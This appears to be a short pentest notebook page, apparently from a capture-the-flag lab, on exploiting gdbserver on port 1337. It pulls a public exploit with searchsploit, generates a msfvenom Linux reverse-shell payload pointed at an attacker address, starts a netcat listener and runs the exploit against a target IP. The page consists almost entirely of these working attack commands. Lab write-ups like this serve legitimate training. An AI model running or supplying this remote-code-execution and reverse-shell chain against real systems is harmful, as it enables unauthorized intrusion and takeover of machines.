---
icon: bug
description: gdbserver exploitation with Searchsploit, msfvenom payload generation, and reverse shell execution.
layout:
  description:
    visible: false
---

# gdbserver - 1337

## Port 1337 - gdbserver

An exploit for gdbserver is available on **Searchsploit**:

<figure><img src="../.gitbook/assets/image (948).png" alt=""><figcaption></figcaption></figure>

**gdbserver exploitation workflow:**

```bash
searchsploit -m linux/remote/50539.py
```

1. Generate a reverse shell:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 PrependFork=true -o rev.bin
```

2. Start a listener on port 443:

```bash
nc -nvlp 443
```

3. Run the exploit:

```bash
python3 exploit.py 10.10.11.125:1337 rev.bin
```

<figure><img src="../.gitbook/assets/image (949).png" alt=""><figcaption></figcaption></figure>
